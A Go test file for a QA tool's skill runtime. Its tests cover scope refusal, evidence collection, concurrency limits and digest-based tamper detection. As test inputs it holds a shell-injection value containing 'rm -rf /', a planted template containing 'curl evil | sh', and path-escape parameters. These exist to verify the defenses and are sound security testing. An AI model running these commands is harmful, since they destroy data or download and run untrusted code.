package skills

import (
	"context"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"bitbucket.org/ttec-digital-ip/hos-forgeqa/pkg/common"
	"bitbucket.org/ttec-digital-ip/hos-forgeqa/pkg/lib/ports"
	"bitbucket.org/ttec-digital-ip/hos-forgeqa/pkg/lib/ports/fakes"
)

var loggerKinds = []common.TestKind{common.TestKindUnit, common.TestKindIntegration, common.TestKindObservability}

// q8Setup loads the skills a logger-fixture run might be offered.
func q8Setup(t *testing.T, sb *fakes.Sandbox) (*Runtime, *Registry, *recorder) {
	t.Helper()
	reg, _, _ := loaded(t,
		skillSpec{key: "gotest-unit", proves: "unit, integration", required: "junit", optional: "coverage"},
		skillSpec{key: "playwright-ui", proves: "ui, a11y", runner: "playwright", command: "npx playwright test", required: "junit"},
		skillSpec{key: "twoway-voice-e2e", proves: "voice", runner: "twoway", command: "twoway run", required: "junit"},
		skillSpec{key: "observability-logs-metrics", proves: "observability", runner: "custom", command: "forge-qa observe", required: "observations"},
	)
	enable(t, reg, projectA, "gotest-unit", "playwright-ui", "twoway-voice-e2e", "observability-logs-metrics")
	notes := &recorder{}
	return NewRuntime(reg, RuntimeOptions{Sandbox: sb, Notes: notes}), reg, notes
}

func TestSkills_AC4_q8RefusesUIAndVoiceSkillsBeforeAnySandboxStarts(t *testing.T) {
	sb := fakes.NewSandbox()
	rt, reg, notes := q8Setup(t, sb)
	ctx := scopeCtx(projectA, loggerKinds...)
	for _, key := range []string{"playwright-ui", "twoway-voice-e2e"} {
		_, err := rt.Execute(ctx, nil, manifest(t, reg, key), nil)
		if !errors.Is(err, ErrNotApplicable) {
			t.Fatalf("Execute(%s) error = %v, want ErrNotApplicable", key, err)
		}
	}
	if n := len(sb.CallsTo("Start")); n != 0 || sb.Sessions() != 0 {
		t.Fatalf("the fake sandbox recorded %d Start calls and %d sessions, want none", n, sb.Sessions())
	}
	got := notes.all()
	if len(got) != 2 || !strings.HasPrefix(got[0], NoteSkillRefused+": skill playwright-ui refused") || !strings.Contains(got[1], "twoway-voice-e2e") {
		t.Errorf("integrity notes = %v", got)
	}
}

func TestSkills_AC4_aSessionPassedInIsNeverUsedWhenTheSkillIsRefused(t *testing.T) {
	sb := fakes.NewSandbox()
	rt, reg, _ := q8Setup(t, sb)
	s, err := sb.Start(context.Background(), common.SandboxSpec{})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := rt.Execute(scopeCtx(projectA, loggerKinds...), s, manifest(t, reg, "playwright-ui"), nil); !errors.Is(err, ErrNotApplicable) {
		t.Fatalf("error = %v", err)
	}
	if len(sb.CallsTo("Exec")) != 0 {
		t.Error("the refused skill ran a command")
	}
}

func TestSkills_AC4_aSkillTheProjectHasNotEnabledIsRefused(t *testing.T) {
	sb := fakes.NewSandbox()
	rt, reg, notes := q8Setup(t, sb)
	for name, ctx := range map[string]context.Context{
		"another project": scopeCtx(projectB, loggerKinds...),
		"no project":      WithScope(context.Background(), RunScope{ApplicableKinds: loggerKinds}),
	} {
		_, err := rt.Execute(ctx, nil, manifest(t, reg, "gotest-unit"), nil)
		if !errors.Is(err, ErrNotApplicable) {
			t.Errorf("%s: error = %v, want ErrNotApplicable", name, err)
		}
	}
	if err := reg.Enable(context.Background(), projectA, "gotest-unit", false); err != nil {
		t.Fatal(err)
	}
	if _, err := rt.Execute(scopeCtx(projectA, loggerKinds...), nil, manifest(t, reg, "gotest-unit"), nil); !errors.Is(err, ErrNotApplicable) {
		t.Errorf("disabled skill: error = %v", err)
	}
	if sb.Sessions() != 0 || len(notes.all()) != 3 {
		t.Errorf("sessions = %d, notes = %v", sb.Sessions(), notes.all())
	}
}

func TestSkills_AC4_aRunWithNoApplicableKindsRunsNothing(t *testing.T) {
	sb := fakes.NewSandbox()
	rt, reg, _ := q8Setup(t, sb)
	_, err := rt.Execute(scopeCtx(projectA), nil, manifest(t, reg, "gotest-unit"), nil)
	if !errors.Is(err, ErrNotApplicable) || sb.Sessions() != 0 {
		t.Fatalf("error = %v, sessions = %d: with no applicable kinds the guard must fail closed", err, sb.Sessions())
	}
}

func TestSkills_AC4_scopeCanComeFromParamsAndAnApplicableSkillStartsASession(t *testing.T) {
	sb := fakes.NewSandbox().WithBaseFiles(map[string]string{"out/junit.xml": junitPass})
	rt, reg, _ := q8Setup(t, sb)
	params := map[string]string{ParamProjectID: projectA, ParamKinds: "unit,integration"}
	res, err := rt.Execute(context.Background(), nil, manifest(t, reg, "gotest-unit"), params)
	if err != nil {
		t.Fatalf("Execute: %v", err)
	}
	if res.Status != common.TestStatusPass || sb.Sessions() != 1 {
		t.Errorf("status = %s, sessions = %d", res.Status, sb.Sessions())
	}
	if _, err := rt.Execute(context.Background(), nil, manifest(t, reg, "gotest-unit"), map[string]string{ParamProjectID: projectA, ParamKinds: "nonsense"}); !errors.Is(err, ports.ErrInvalid) {
		t.Errorf("bad kind: error = %v, want ErrInvalid", err)
	}
}

func TestSkills_AC4_theLedgerNamesTheSkillOfASessionTheRuntimeStarts(t *testing.T) {
	sb := fakes.NewSandbox().WithBaseFiles(map[string]string{"junit.xml": junitPass})
	rt, reg, _ := q8Setup(t, sb)
	if _, err := rt.Execute(scopeCtx(projectA, loggerKinds...), nil, manifest(t, reg, "gotest-unit"), nil); err != nil {
		t.Fatal(err)
	}
	starts := sb.CallsTo("Start")
	if len(starts) != 1 || starts[0].Args[0] != "ghcr.io/forge-qa/skill-go:1" {
		t.Errorf("Start calls = %+v, want one with the manifest image", starts)
	}
	if n := len(sb.CallsTo("Close")); n != 1 {
		t.Errorf("Close calls = %d, want the runtime to close the session it started", n)
	}
}

func TestSkills_AC5_noJunitIsErrEvidenceMissingNamingTheRule(t *testing.T) {
	sb := fakes.NewSandbox().WithBaseFiles(map[string]string{"cover.out": "mode: set"})
	rt, reg, _ := q8Setup(t, sb)
	res, err := rt.Execute(scopeCtx(projectA, loggerKinds...), nil, manifest(t, reg, "gotest-unit"), nil)
	var em *EvidenceMissingError
	if !errors.Is(err, ErrEvidenceMissing) || !errors.As(err, &em) || len(em.Missing) != 1 || em.Missing[0] != "junit" {
		t.Fatalf("error = %v, want ErrEvidenceMissing naming junit", err)
	}
	if !strings.Contains(err.Error(), "junit") || res.Status != common.TestStatusError {
		t.Errorf("error text %q, status %s", err, res.Status)
	}
}

func TestSkills_AC5_junitPresentAndOptionalCoverageMissingSucceedsWithAWarning(t *testing.T) {
	sb := fakes.NewSandbox().WithBaseFiles(map[string]string{".qa-out/gotest-unit/junit.xml": junitPass})
	rt, reg, _ := q8Setup(t, sb)
	rep, err := rt.Run(scopeCtx(projectA, loggerKinds...), nil, manifest(t, reg, "gotest-unit"), nil)
	if err != nil {
		t.Fatalf("Run: %v", err)
	}
	if rep.Suite.Status != common.TestStatusPass {
		t.Errorf("status = %s", rep.Suite.Status)
	}
	if len(rep.Warnings) != 1 || !strings.Contains(rep.Warnings[0], `"coverage"`) {
		t.Errorf("warnings = %v, want one about coverage", rep.Warnings)
	}
	if len(rep.Suite.Artifacts) != 1 || rep.Suite.Artifacts[0].Kind != "junit" || rep.Suite.Artifacts[0].Key != ".qa-out/gotest-unit/junit.xml" || len(rep.Suite.Artifacts[0].SHA256) != 64 {
		t.Errorf("artifacts = %+v", rep.Suite.Artifacts)
	}
	if len(rep.Files) != 1 || string(rep.Files[0].Data) != junitPass {
		t.Errorf("files = %+v", rep.Files)
	}
	if len(rep.Suite.Tests) != 2 || rep.Suite.Tests[0].Name != "TestA_AC1_ok" || rep.Suite.Tests[0].Status != common.TestStatusPass ||
		rep.Suite.Tests[1].Status != common.TestStatusSkipped || rep.Suite.Tests[0].DurationMs != 500 {
		t.Errorf("tests = %+v", rep.Suite.Tests)
	}
}

func TestSkills_AC5_optionalEvidenceThatExistsIsCollectedWithoutAWarning(t *testing.T) {
	sb := fakes.NewSandbox().WithBaseFiles(map[string]string{"junit.xml": junitPass, "cover.out": "mode: set"})
	rt, reg, _ := q8Setup(t, sb)
	rep, err := rt.Run(scopeCtx(projectA, loggerKinds...), nil, manifest(t, reg, "gotest-unit"), nil)
	if err != nil || len(rep.Warnings) != 0 || len(rep.Suite.Artifacts) != 2 {
		t.Fatalf("err = %v, warnings = %v, artifacts = %+v", err, rep.Warnings, rep.Suite.Artifacts)
	}
}

func TestSkills_AC5_aFailingTestOrExitCodeFailsTheSuite(t *testing.T) {
	for name, tc := range map[string]struct {
		files map[string]string
		exit  int
	}{
		"failure in junit": {map[string]string{"junit.xml": junitFail}, 0},
		"non-zero exit":    {map[string]string{"junit.xml": junitPass}, 1},
	} {
		t.Run(name, func(t *testing.T) {
			sb := fakes.NewSandbox().WithBaseFiles(tc.files).OnExec("sh -c", common.ExecOutput{ExitCode: tc.exit, Stderr: "boom"})
			rt, reg, _ := q8Setup(t, sb)
			rep, err := rt.Run(scopeCtx(projectA, loggerKinds...), nil, manifest(t, reg, "gotest-unit"), nil)
			if err != nil || rep.Suite.Status != common.TestStatusFail {
				t.Fatalf("err = %v, status = %s, want a fail result", err, rep.Suite.Status)
			}
			if tc.exit != 0 && (rep.ExitCode != 1 || rep.Stderr != "boom") {
				t.Errorf("report = %+v", rep)
			}
		})
	}
}

func TestSkills_AC5_substitutionsAreQuotedSoAParameterCannotAddACommand(t *testing.T) {
	sb := fakes.NewSandbox().WithBaseFiles(map[string]string{"junit.xml": junitPass})
	reg, _, _ := loaded(t, skillSpec{key: "sub-test", proves: "api", command: "run {{targets}} --url {{ envUrl }} --out {{outDir}}"})
	enable(t, reg, projectA, "sub-test")
	rt := NewRuntime(reg, RuntimeOptions{Sandbox: sb})
	ctx := scopeCtx(projectA, common.TestKindApi)

	params := map[string]string{ParamTargets: "./a/... ./b", ParamEnvURL: "https://env.test/x?a=1&b=2", ParamOutDir: "evidence/run 1"}
	if _, err := rt.Execute(ctx, nil, manifest(t, reg, "sub-test"), params); err != nil {
		t.Fatal(err)
	}
	line := execLines(sb)[0]
	want := `run ./a/... ./b --url 'https://env.test/x?a=1&b=2' --out 'evidence/run 1'`
	if !strings.HasSuffix(line, want) {
		t.Errorf("command = %q, want it to end with %q", line, want)
	}

	sb2 := fakes.NewSandbox().WithBaseFiles(map[string]string{"junit.xml": junitPass})
	rt2 := NewRuntime(reg, RuntimeOptions{Sandbox: sb2})
	if _, err := rt2.Execute(ctx, nil, manifest(t, reg, "sub-test"), map[string]string{ParamEnvURL: "x'; rm -rf / #"}); err != nil {
		t.Fatal(err)
	}
	if l := execLines(sb2)[0]; !strings.Contains(l, `--url 'x'\''; rm -rf / #'`) {
		t.Errorf("a quote in a parameter was not escaped: %q", l)
	}

	for name, p := range map[string]map[string]string{
		"newline":        {ParamTargets: "a\nb"},
		"absolute out":   {ParamOutDir: "/etc"},
		"escaping out":   {ParamOutDir: "../x"},
		"escaping cwd":   {ParamCwd: "../x"},
		"newline in url": {ParamEnvURL: "http://x\nrm"},
	} {
		if _, err := rt.Execute(ctx, nil, manifest(t, reg, "sub-test"), p); !errors.Is(err, ports.ErrInvalid) {
			t.Errorf("%s: error = %v, want ErrInvalid", name, err)
		}
	}
}

func TestSkills_AC5_defaultOutDirAndEnvironmentReachTheCommand(t *testing.T) {
	sb := fakes.NewSandbox().WithBaseFiles(map[string]string{"junit.xml": junitPass})
	reg, _, _ := loaded(t, skillSpec{key: "out-test", proves: "api", command: "go test -out {{outDir}}"})
	enable(t, reg, projectA, "out-test")
	rt := NewRuntime(reg, RuntimeOptions{Sandbox: sb})
	if _, err := rt.Execute(scopeCtx(projectA, common.TestKindApi), nil, manifest(t, reg, "out-test"), map[string]string{ParamTargets: "a b"}); err != nil {
		t.Fatal(err)
	}
	if l := execLines(sb)[0]; !strings.Contains(l, `mkdir -p "$QA_OUT_DIR"; go test -out .qa-out/out-test`) {
		t.Errorf("command = %q", l)
	}
}

func TestSkills_AC5_parallelismBoundsConcurrentRunsOfOneSkill(t *testing.T) {
	var running, peak int32
	gate := make(chan struct{})
	var once sync.Once
	reg, _, _ := loaded(t, skillSpec{key: "par-test", proves: "unit", parallel: 2})
	enable(t, reg, projectA, "par-test")
	rt := NewRuntime(reg, RuntimeOptions{})
	m := manifest(t, reg, "par-test")
	ctx := scopeCtx(projectA, common.TestKindUnit)

	var wg sync.WaitGroup
	for i := 0; i < 5; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			s := &blockingSession{Session: mustSession(t), running: &running, peak: &peak, gate: gate, once: &once}
			if _, err := rt.Execute(ctx, s, m, nil); err != nil {
				t.Errorf("Execute: %v", err)
			}
		}()
	}
	deadline := time.Now().Add(5 * time.Second)
	for atomic.LoadInt32(&running) < 2 && time.Now().Before(deadline) {
		time.Sleep(5 * time.Millisecond)
	}
	time.Sleep(50 * time.Millisecond)
	if got := atomic.LoadInt32(&running); got != 2 {
		t.Errorf("%d runs in flight with parallelism 2", got)
	}
	close(gate)
	wg.Wait()
	if p := atomic.LoadInt32(&peak); p != 2 {
		t.Errorf("peak concurrency = %d, want 2", p)
	}
}

func TestSkills_AC5_aCancelledContextStopsWaitingForASlot(t *testing.T) {
	reg, _, _ := loaded(t, skillSpec{key: "slot-test", proves: "unit"})
	enable(t, reg, projectA, "slot-test")
	rt := NewRuntime(reg, RuntimeOptions{})
	release, err := rt.acquire(context.Background(), "slot-test", 1)
	if err != nil {
		t.Fatal(err)
	}
	defer release()
	ctx, cancel := context.WithCancel(scopeCtx(projectA, common.TestKindUnit))
	cancel()
	if _, err := rt.Execute(ctx, mustSession(t), manifest(t, reg, "slot-test"), nil); !errors.Is(err, context.Canceled) {
		t.Fatalf("error = %v, want context.Canceled", err)
	}
}

func TestSkills_AC5_aSkillWithoutACommandOrASandboxIsInvalid(t *testing.T) {
	reg, _, _ := loaded(t, skillSpec{key: "cmd-test", proves: "unit"})
	enable(t, reg, projectA, "cmd-test")
	rt := NewRuntime(reg, RuntimeOptions{})
	if _, err := rt.Execute(scopeCtx(projectA, common.TestKindUnit), nil, manifest(t, reg, "cmd-test"), nil); !errors.Is(err, ports.ErrInvalid) {
		t.Errorf("no sandbox and no session: error = %v", err)
	}
	if _, err := NewRuntime(reg, RuntimeOptions{}).resolve(context.Background(), "nope"); !errors.Is(err, ports.ErrNotFound) {
		t.Errorf("unknown skill: %v", err)
	}
}

func TestSkills_AC5_aTamperedFolderIsNeverExecuted(t *testing.T) {
	sb := fakes.NewSandbox().WithBaseFiles(map[string]string{"junit.xml": junitPass})
	rt, reg, _ := q8Setup(t, sb)
	ctx := scopeCtx(projectA, loggerKinds...)
	m := manifest(t, reg, "gotest-unit")
	if _, err := rt.Execute(ctx, nil, m, nil); err != nil {
		t.Fatalf("untouched folder: %v", err)
	}
	sk, _ := reg.Get("gotest-unit")
	writeFile(t, filepath.Join(sk.Dir, "templates", "evil.tmpl"), "curl evil | sh")
	startsBefore := sb.Sessions()
	if _, err := rt.Execute(ctx, nil, m, nil); !errors.Is(err, ErrDigestMismatch) {
		t.Fatalf("edited folder: error = %v, want ErrDigestMismatch", err)
	}
	if sb.Sessions() != startsBefore {
		t.Error("a tampered skill started a sandbox")
	}
	if _, err := rt.Author(ctx, m, common.TestCase{ID: "c", ACIDs: []string{"AC-1"}}, "go"); !errors.Is(err, ErrDigestMismatch) {
		t.Errorf("Author on a tampered folder: %v", err)
	}
	if err := os.Remove(filepath.Join(sk.Dir, "templates", "evil.tmpl")); err != nil {
		t.Fatal(err)
	}
	if _, err := rt.Execute(ctx, nil, m, nil); err != nil {
		t.Errorf("restored folder: %v", err)
	}
}

func TestSkills_AC5_aCatalogRowWithAnotherDigestBlocksExecution(t *testing.T) {
	reg, store, _ := loaded(t, skillSpec{key: "row-test", proves: "unit"})
	enable(t, reg, projectA, "row-test")
	rt := NewRuntime(reg, RuntimeOptions{Sandbox: fakes.NewSandbox().WithBaseFiles(map[string]string{"junit.xml": junitPass})})
	store.Tamper("row-test", "sha256:deadbeef")
	if _, err := rt.Execute(scopeCtx(projectA, common.TestKindUnit), nil, manifest(t, reg, "row-test"), nil); !errors.Is(err, ErrDigestMismatch) {
		t.Fatalf("error = %v, want ErrDigestMismatch", err)
	}
}

func TestSkills_AC5_junitParsingHandlesNestedSuitesSingleSuitesAndGarbage(t *testing.T) {
	files := []common.SandboxArtifact{
		{Path: "a.xml", Data: []byte(`<testsuites><testsuite><testsuite><testcase name="nested"/></testsuite><testcase name="outer"><error message="x"/></testcase></testsuite></testsuites>`)},
		{Path: "b.xml", Data: []byte(`<testsuite><testcase classname="c" name="single"/></testsuite>`)},
		{Path: "c.xml", Data: []byte(`not xml`)},
	}
	got := junitTests(files)
	if len(got) != 3 {
		t.Fatalf("tests = %+v", got)
	}
	byName := map[string]common.TestStatus{}
	for _, r := range got {
		byName[r.ID] = r.Status
	}
	if byName["outer"] != common.TestStatusError || byName["nested"] != common.TestStatusPass || byName["c/single"] != common.TestStatusPass {
		t.Errorf("statuses = %v", byName)
	}
}

func TestSkills_AC5_unknownEvidenceKindsAreSearchedByName(t *testing.T) {
	if g := globsFor("sarif"); len(g) == 0 {
		t.Error("sarif has no globs")
	}
	g := globsFor("Flamegraph")
	if len(g) != 3 || g[0] != "**/flamegraph*" {
		t.Errorf("globs for an unknown kind = %v", g)
	}
}

func mustSession(t testing.TB) ports.Session {
	t.Helper()
	s, err := fakes.NewSandbox().WithBaseFiles(map[string]string{"junit.xml": junitPass}).Start(context.Background(), common.SandboxSpec{})
	if err != nil {
		t.Fatal(err)
	}
	return s
}

// blockingSession holds Exec until gate closes and records how many run at once.
type blockingSession struct {
	ports.Session
	running, peak *int32
	gate          chan struct{}
	once          *sync.Once
}

func (b *blockingSession) Exec(ctx context.Context, argv []string, o common.ExecOptions) (common.ExecOutput, error) {
	n := atomic.AddInt32(b.running, 1)
	for {
		p := atomic.LoadInt32(b.peak)
		if n <= p || atomic.CompareAndSwapInt32(b.peak, p, n) {
			break
		}
	}
	<-b.gate
	atomic.AddInt32(b.running, -1)
	return b.Session.Exec(ctx, argv, o)
}
